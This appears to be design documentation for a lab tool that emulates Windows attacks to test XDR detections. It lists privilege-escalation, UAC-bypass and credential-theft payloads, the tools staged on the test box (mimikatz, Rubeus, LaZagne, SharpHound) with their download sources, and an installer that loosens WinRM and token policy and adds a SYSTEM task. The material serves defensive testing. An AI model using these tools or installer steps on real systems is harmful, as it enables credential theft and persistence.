| `uac_silentcleanup` | T1548.002 | Saves and overrides the HKCU `Environment\windir` variable, triggers the DiskCleanup SilentCleanup scheduled task, and restores the original value immediately and in cleanup using `logsim-<tag>-silentcleanup.state.json`. |
| `printspoofer_token` | T1134.001 | Runs staged PrintSpoofer to attempt token impersonation; reports a service-context caveat when not running in a privileged service-context token. Reports `missing` if unstaged. |
| `godpotato_token` | T1068 | Runs staged GodPotato to attempt token impersonation with the same service-context caveat and `missing` handling. |
| `service_registry_perms` | T1574.011 | Read-only scan of service registry key ACLs for non-privileged write rights. |
| `unquoted_service_path` | T1574.009 | Scans existing services for unquoted `ImagePath` values with spaces, then creates, starts and deletes a temporary unquoted service pointing at a spaced scratch directory. Cleanup removes its artifacts and the service. |

The eight new staged tools are appended to `kickstarter.EXTRA_TOOLS` and mapped from payload names in `Stage-Tools`'s `$payloadTools`; `Stage-ExtraTools` stages them on Kickstarter first run/refresh. As in Tranche 3, a tool that the agent quarantines or that was never staged makes its payload report `missing: true` and judge False — never a detector miss.

| Extra tool | Staged file under `C:\ProgramData\LogSim` | Source | Payloads |
|---|---|---|---|
| `sharpdpapi` | `SharpDPAPI.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw GitHub) | `sharpdpapi` |
| `sharpchrome` | `SharpChrome.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw GitHub) | `sharpchrome` |
| `rubeus` | `Rubeus.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw GitHub) | `rubeus_kerberoast`, `rubeus_asreproast`, `rubeus_ticket` |
| `sharphound` | `SharpHound.exe` | SpecterOps SharpHound v2.18.0 Windows zip, member `SharpHound.exe` | `sharphound_recon` |
| `certify` | `Certify.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw GitHub) | `certify_adcs` |
| `whisker` | `Whisker.exe` | `Flangvik/SharpCollection` (NetFramework_4.7_x64) | `whisker_shadow_cred` |
| `printspoofer` | `PrintSpoofer64.exe` | `itm4n/PrintSpoofer` v1.0 release | `printspoofer_token` |
| `godpotato` | `GodPotato-NET4.exe` | `BeichenDream/GodPotato` V1.20 release | `godpotato_token` |

Notes:

- **AD lab dependency.** `xdr_kerberos_ad` needs a domain-joined workstation plus Cortex-agent coverage on the DC/CA; off-domain payloads record `domain_joined: false` and fail gracefully. All credential/AD tool output is inspected in memory only — no harvested secrets are written to disk. SharpHound's per-tag output directory is removed in cleanup.
- **Reversible UAC/token probes.** The UAC payloads remove their HKCU keys/overrides immediately after launching the auto-elevating binary and again in cleanup; `uac_silentcleanup` saves its original value in `logsim-<tag>-silentcleanup.state.json` and restores it. `printspoofer_token` and `godpotato_token` report a service-context caveat when the WinRM session is not running in an impersonation-capable service token. Admin-required paths report blocked/no-change gracefully on an unelevated box.
- **Service probe scope.** `service_registry_perms` is read-only. `unquoted_service_path` creates a temporary service beneath a spaced scratch directory only to exercise the unquoted-path launch shape, then stops/deletes it and removes its artifacts in cleanup; any existing unquoted services are only reported.
- **Sustained tamper.** In `xdr_ransomware`, `firewall_disable`, `bcdedit_recovery` and `backup_service_stop` hold their changes until chain cleanup restores the captured originals (same model as the sustained-tamper chains above); `vss_shadow_delete` still only deletes a shadow copy the payload created itself.

### Atomic-test-backed stages (vetted, by test number)

For techniques better served by a community-reviewed test than a bespoke payload, a story step just references an **Atomic Red Team** test by pinned number (`_wa("T1548.002", "4")`); the executor runs `Invoke-AtomicTest` on the box. Nothing offensive is authored here — the technique content is Atomic's, installed by the Kickstarter, and prereqs resolve **only** for the pinned test number (so the heavier variants' downloads, e.g. the UACME/WinPwn tests under T1548.002, are never pulled).

`xdr_privesc` fills **Privilege Escalation** (no other story covered it), as a priv-esc → evasion → foothold chain of three vetted, non-destructive, self-contained, cleanup-capable tests:

| Step | Atomic test | What it does |
|---|---|---|
| Privilege Escalation | **T1548.002-4** | Bypass UAC via Fodhelper (PowerShell) — HKCU `ms-settings` hijack; cleanup deletes the key |
| Defense Evasion | **T1036.003-7** | Masquerading — copy `cmd.exe` to `%TEMP%\svchost.exe`, run it, stop it; cleanup removes the copy |
| Persistence | **T1136.001-4** | Create a local user via `net.exe`; cleanup deletes the account |

Each pinned test was chosen because it is Windows, has Atomic cleanup, and needs no remote download.

`xdr_lolbin` adds two more Atomic-backed stages (Execution + Defense Evasion):

| Step | Atomic test | What it does |
|---|---|---|
| Execution | **T1047-5** | WMI Execute Local Process — `wmic process call create notepad.exe`; cleanup ends the process |
| Defense Evasion | **T1197-1** | Bitsadmin Download — `bitsadmin /transfer` creates a BITS job that fetches a benign Atomic-repo markdown (not executed); cleanup deletes the file |

The BITS job's download target is a benign public markdown; a failed fetch is non-fatal since the BITS **job creation** is the telemetry. `wmic` is present on this Windows 10 box (note: Microsoft deprecates it and disables it by default on Windows 11 24H2+).

(A firewall-tamper stage, T1562.004, was left out of the Atomic-backed set: its Atomic definition 404'd on both the raw and HTML paths at build time, so no test number is pinned rather than guess one. The `xdr_evasion2` story covers T1562.004 with the `firewall_disable` builtin instead.)

### Story check (offline)

`validate.py` checks every story against the repo before anything fires. It doesn't need a tenant or the box.

- **Errors:**
  - a network `module` that matches no module `NAME`
  - an `event` that the named module never emits
  - a step with no ATT&CK technique id
  - malformed `test_numbers`

  A YAML story with errors is **not registered**. The loader prints why. A run of an invalid story aborts before it connects to the box.
- **Warnings:**
  - a technique outside the validated palette
  - a correlation rule name that is missing from `XSIAM imports/rule_ids.json`

  The story still runs. The console's story picker shows the warnings.

### Network vendors: Palo Alto NGFW by default

Every story step's network signal has a **Palo Alto Networks NGFW** rendering, and PAN is the only network vendor sent by default. Infoblox, Zscaler, Cisco Firepower, Check Point and Fortinet are opt-in per run. Tick them under **Network logs** in the console, or send `network_vendors: [...]` with the module names. Unselected vendors' events are skipped, counted in `summary.vendors_skipped`, and left out of the scorecard. The Infoblox DHCP identity anchor is an Infoblox log, so it follows the Infoblox box. The Windows logon anchor is always sent.

The PAN events are derived from each step's other-vendor events (`stories.PANW_EQUIVALENT`, applied in `_annotate`, so YAML stories get them too). A step that already lists PAN events keeps its own.

| Other-vendor event | PAN NGFW event | Detector it is built for |
|---|---|---|
| `C2_BEACON`, `web_c2_beacon`, `C2_EGRESS` | `xdr_c2_beacon`: 10–16 HTTPS callbacks with URL records to the run's C2 domain | none in one run (not scored) |
| `DNS_TUNNEL` | `dns_tunnel_pattern` | none (qname entropy isn't in CEF traffic) |
| `port_scan` | `port_scan` | Suspicious port scan |
| `smb_share_enumeration`, `smb_new_host_lateral`, `smb_rare_file_transfer` | `rare_smb` | Rare SMB session to a remote host |
| `rdp_lateral` | `rare_rdp` | Rare RDP session to a remote host |
| `data_exfil` | `large_upload_https` | Large Upload (HTTPS) |
| `large_download`, `sandbox_threat` | `xdr_web_download`: the exact URL a builtin payload fetched (e.g. the WildFire test PE over HTTP/80), else a large binary | none (not scored) |
| `reverse_ssh_tunnel` | `unusual_ssh_external` | Unusual SSH activity with tunnel characteristics to external destination |

In `panw_ngfw.py`, an orchestrated call pins the actor (`session_context["_xdr_actor"]`), so every PAN generator emits from the box's internal IP, user and host. The firewall logs the pre-NAT client. `xdr_c2_beacon` and `xdr_web_download` are orchestration-only and never drawn in ambient generation.

Scoring: one alert counts for at most one detection row. The most specific row (longest name) claims it first, so a single "Suspicious port scan" alert can't satisfy both PAN's row and Zscaler's "Port Scan".

### Fresh C2 domain per run (default on)

The shipped C2 correlation rules suppress repeats for 1 hour, keyed on source IP plus domain. Every run fires from the same box IP, so rerunning a story within the hour silences those rules: the logs arrive, but no alert fires. On 2026-11-18, Check Point, Fortinet and Infoblox stayed silent on a rerun 33 minutes later.

By default each run therefore adds a 4-character random tag to every story domain, for example `update-check-svc.net` → `update-check-svc-k3f9.net`. The tag goes into step params, technique input args and network contexts. Distinct domains stay distinct. The mapping is saved as `summary.run_domains`, and the scorecard uses it to recognise the run's alerts, including on a later Re-score.

To turn it off, untick **Fresh C2 domain each run** in the console, or send `fresh_domains: false`. Setting a domain override also turns it off.

### Scorecard read-back

- **Sources:** the analytics and correlation sources (`XDR Analytics`, `XDR Analytics BIOC`, `Correlation`) plus the agent sources (`XDR Agent`, `XDR BIOC`, `XDR IOC`). The box's own Cortex detections arrive as `XDR Agent`.
- **Only the run's alerts count.** An expected detection is matched only by an alert that carries one of the run's markers (listed under "Also fired for this run" below). A same-named alert from background traffic or another host is shown on the missed row as "did fire, but not for this run" and is not counted.
- **Endpoint rows match by technique:** the step's ATT&CK id is compared with the alert's `mitre_technique_id_and_name` tags. A tag of the same technique, its parent, or one of its sub-techniques counts. The step's name fragments are only a fallback.
- **Fetch size:** alerts are fetched newest first, 30 per minute of window, between 300 and 3,000. When the cap is hit, the scorecard flags it as `truncated`, because the run's earliest alerts may have been cut off.
- **Window:** from the run's `started_at`, minus 5 minutes, to now, with a minimum of 15 minutes. It is recomputed whenever the scorecard is pulled, so a later **Re-score** still reaches the run's first alerts.
- **Also fired for this run:** alerts that no expectation claimed, but that carry one of the run's own markers. The markers are:
  - the box user (`user`, `DOMAIN\user`, `user@…`)
  - the box host's short name
  - the box's internal IP
  - a domain the run used

  The egress IP is deliberately not a marker: it is the office's shared NAT address, so background traffic carries it too.
- **Cases:** every alert from `get_alerts_multi_events` carries its `case_id`. The scorecard judges whether the run landed in one case from those ids. It falls back to the user/host incident lookup only when no run alert has a case yet. Detected alerts with no `case_id` are listed separately. Those alerts were not grouped into any case, and in a 2026-11-18 sample of this tenant they were all low severity.
- **Console links:** case numbers and alert names open the item in the Cortex console in a new tab: cases at `/case?caseid=<case id>`, alerts at `/issue-view/<alert id>`. Repeated "also fired" alerts get a numbered link per alert (up to 10). The console address is `XSIAM_API_BASE` without `api-`, or `XSIAM_CONSOLE_URL` when set. Scorecards saved before this change show plain ids until re-scored.

## The Kickstarter (console-generated one-shot installer)

`modules/xdr_orchestration/kickstarter.py` renders a self-contained PowerShell script from the running console's own values (its IP/URL, a scoped token, exactly the atomics the stories need, and the builtin-payload tooling they need). Download it from the screen's **Workstation installer** button or `GET /api/v1/attack/kickstarter`. Run it **elevated** on a bare box and it: enables WinRM (firewall scoped to the console IP + `LocalAccountTokenFilterPolicy`), installs Invoke-AtomicRedTeam + the story prereqs **unattended** (NuGet/PSGallery/powershell-yaml pre-satisfied), **stages builtin-payload tooling** — ProcDump plus the `EXTRA_TOOLS` payload binaries: Tranche-3 (`PsExec64`, `nmap`, `7zr`, `plink`, `winPEASx64`), credential-theft (`mimikatz.exe`, `LaZagne.exe`) and Tranche-8 (`SharpDPAPI`, `SharpChrome`, `Rubeus`, `SharpHound`, `Certify`, `Whisker`, `PrintSpoofer64`, `GodPotato-NET4`) — into `C:\ProgramData\LogSim`; `$payloadTools` maps each payload name to its tool and staging uses the live manifest. It also verifies the Cortex agent, self-checks (mirrors preflight), checks outbound connectivity for the run-time download stages, and phones home readiness to `/api/v1/attack/register`. Idempotent; ships with `-Uninstall` (which also removes the staged tools). Lab-only, watermarked.

**What the box needs for each stage, and who provides it:** the Atomic steps use Invoke-AtomicRedTeam + `-GetPrereqs` (installed). `procdump_lsass` needs ProcDump — **staged** by the Kickstarter (`all_builtin_payloads()` tells it which tools to stage), and the payload copies the staged copy at run time, falling back to a live download from `live.sysinternals.com` if the box was not kickstarted. `squiblydoo` (regsvr32 + scrobj.dll) and `vss_shadow_delete` (vssadmin) use **built-in Windows binaries** — nothing to download. The admin's full token for LSASS access (SeDebugPrivilege) comes from `LocalAccountTokenFilterPolicy=1`. The only stage that cannot be pre-staged is `wildfire_pe`: it must download a **fresh-hash** test PE from `wildfire.paloaltonetworks.com` (plain HTTP) every run, so the Kickstarter instead verifies that host is reachable (warn-only — not every run uses it).

### Run once: self-heal + live manifest

The Kickstarter is built so a **single run sticks** — you should not have to regenerate or re-run it as stories grow or the box drifts.

- **Self-heal scheduled task.** The first run copies the script to `C:\ProgramData\LogSim\logsim-kickstarter.ps1` and registers a task **`LogSim XDR Self-Heal`** (at boot + daily 03:00, as `SYSTEM`) that re-runs it in **`-Refresh`** mode. Refresh re-asserts WinRM + the scoped firewall rule + `LocalAccountTokenFilterPolicy`, so a reboot or GPO sweep can't leave the box red, and ensures Atomic is present. It's idempotent; you can also run `-Refresh` by hand.
- **Live provisioning manifest.** Each refresh fetches `GET /api/v1/attack/kickstarter/manifest` — the exact Atomic **tests** (`all_atomic_tests()` → each technique with its *pinned* test numbers) and builtin-payload tools (`all_builtin_payloads()`) any registered story needs, computed live from the registry — and installs/stages whatever is **missing** (`-GetPrereqs` is idempotent; tools are staged only when absent). **Add a story later and the box provisions it on its next refresh**, no regenerate, no re-run. If the console is unreachable the refresh falls back to the test/tool list baked into the script at generation time, so an offline box still provisions what it shipped with.
- **Prereqs are scoped to the pinned tests.** The box runs `Invoke-AtomicTest <id> -TestNumbers <n> -GetPrereqs`, never per-technique. This matters: resolving a whole technique makes Atomic try to satisfy *every* test under it, including cloud tests whose prereqs pull the **retired AzureAD module** and LSASS tests whose prereqs download **Process Hacker from a SourceForge mirror** — both of which fail with "failed to meet prerequisites" and neither of which our stories use (the LSASS step is comsvcs.dll, test 2). Scoping to the pinned tests means those downloads are never attempted.
- **Inventory reporting folded in.** Every install and refresh POSTs to `/api/v1/attack/register` not just the PASS/FAIL self-check but an `inventory` (Atomic installed, techniques provisioned, which tools are staged, token policy, whether the self-heal task exists, and the manifest source + mode), so the console's readiness view shows exactly what each box has.
- **Rollback.** `-Uninstall` removes the self-heal task, the staged tools (`C:\ProgramData\LogSim`), WinRM/firewall/token config, and the atomics.

A new tool-based stage added later just needs its staging branch in the Kickstarter's `Stage-Tools` function; the manifest already carries its payload name, so kickstarted boxes stage it automatically on their next refresh.

### Staged tools and extra lab tools (`EXTRA_TOOLS`)

All staged tooling is declared in `kickstarter.EXTRA_TOOLS` (name, on-disk file, URL, and — for a `.zip` — the `member` to extract or `dir` for a portable tree). It is baked into the generated script and served in the manifest as `extra_tools`; `Stage-Tools` maps a payload name to its tool via `$payloadTools`, `Stage-ExtraTools` performs the idempotent, non-fatal download/extract, the inventory reports which tools are staged, and `-Uninstall` removes `C:\ProgramData\LogSim` with the rest. On a prevention-mode box the agent may quarantine a tool on write; that is itself a detection and leaves the tool unstaged.

| Tool | Staged file (`C:\ProgramData\LogSim\...`) | Source | Used by / purpose |
|---|---|---|---|
| `processhacker` | `ProcessHacker.exe` | SourceForge redirector, `processhacker-2.39-bin.zip` (`x64/ProcessHacker.exe`) | Manual/operator use only (e.g. dumping LSASS by hand); not auto-fired |
| `mimikatz` | `mimikatz.exe` | `gentilkiwi/mimikatz` latest `mimikatz_trunk.zip` (`x64/mimikatz.exe`) | `mimikatz` (`xdr_cred_theft`), `mimikatz_dcsync` (`xdr_kerberos_ad`) |
| `lazagne` | `LaZagne.exe` | `AlessandroZ/LaZagne` latest release | `lazagne` (`xdr_cred_theft`) |
| `psexec` | `PsExec64.exe` | Sysinternals `PSTools.zip` | `psexec_local` (`xdr_staged_tools`) |
| `nmap` | `nmap\nmap.exe` (portable tree) | `nmap-7.92-win32.zip` (`dir: nmap`, last Windows zip) | `nmap_scan` (`xdr_staged_tools`) |
| `7zr` | `7zr.exe` | `7-zip.org/a/7zr.exe` | `archive_collected` |
| `plink` | `plink.exe` | PuTTY `w64/plink.exe` | `plink_auth` (`xdr_staged_tools`) |
| `winpeas` | `winPEASx64.exe` | `carlospolop/PEASS-ng` latest release | `winpeas_recon` (`xdr_staged_tools`) |
| `sharpdpapi` | `SharpDPAPI.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw) | `sharpdpapi` (`xdr_dpapi_harvest`) |
| `sharpchrome` | `SharpChrome.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw) | `sharpchrome` (`xdr_dpapi_harvest`) |
| `rubeus` | `Rubeus.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw) | `rubeus_kerberoast`, `rubeus_asreproast`, `rubeus_ticket` (`xdr_kerberos_ad`) |
| `sharphound` | `SharpHound.exe` | SpecterOps SharpHound v2.18.0 Windows zip (`SharpHound.exe`) | `sharphound_recon` (`xdr_kerberos_ad`) |
| `certify` | `Certify.exe` | `r3motecontrol/Ghostpack-CompiledBinaries` (raw) | `certify_adcs` (`xdr_kerberos_ad`) |
| `whisker` | `Whisker.exe` | `Flangvik/SharpCollection` (`NetFramework_4.7_x64`) | `whisker_shadow_cred` (`xdr_kerberos_ad`) |
| `printspoofer` | `PrintSpoofer64.exe` | `itm4n/PrintSpoofer` v1.0 release | `printspoofer_token` (`xdr_privesc_toolkit`) |
| `godpotato` | `GodPotato-NET4.exe` | `BeichenDream/GodPotato` V1.20 release | `godpotato_token` (`xdr_privesc_toolkit`) |

ProcDump is staged separately (not in `EXTRA_TOOLS`) for `procdump_lsass` from `live.sysinternals.com`, with a run-time download fallback. Adding another tool is one entry in `EXTRA_TOOLS` and, if a payload needs it, one `$payloadTools` mapping; kickstarted boxes stage it on their next refresh with no regenerate.

## Roadmap

- **Phase 1 (done):** `connection.py` ✅ → `executor.py` (WinRMAtomic + DryRun) → one reference story → `orchestrator.py`; `/api/v1/attack/*` routes.
- **Phase 4 (done):** 42 stories, 95 builtin payloads, 91 catalogued techniques (stable counts; 44/97/92 including the pre-existing `lolbin` WIP). The 17 payloads in `payloads.py` plus the 78 in `activities.py` — the 25 original advanced activities, the 28 Tranche 2/3/4/5/6 payloads, the `staged_exec` hand-off payload, the 5 Tranche 7 chain-native payloads and the 19 Tranche 8 deeper single-host payloads — use only built-in Windows binaries apart from the staged hacktools and directive tools the Kickstarter places in `C:\ProgramData\LogSim` (Tranche-3 `PsExec64`/`nmap`/`7zr`/`plink`/`winPEASx64`, `mimikatz.exe`/`LaZagne.exe`, and the Tranche-8 `SharpDPAPI`/`SharpChrome`/`Rubeus`/`SharpHound`/`Certify`/`Whisker`/`PrintSpoofer64`/`GodPotato-NET4`); the manifest lists every payload like any other builtin.
- **Phase 2:** data-driven story files, closed-loop incident pull-back, tighter time alignment, MCP tools, the Kickstarter installer.
- **Phase 3:** more executors (Caldera, SSH/Kali), multi-host lateral-movement stories — see the design note [Two-Agent Lateral Movement](xdr-two-agent-lateral-design.md) for the seams a real A→B pivot between two differently-named Cortex-agent boxes would need.
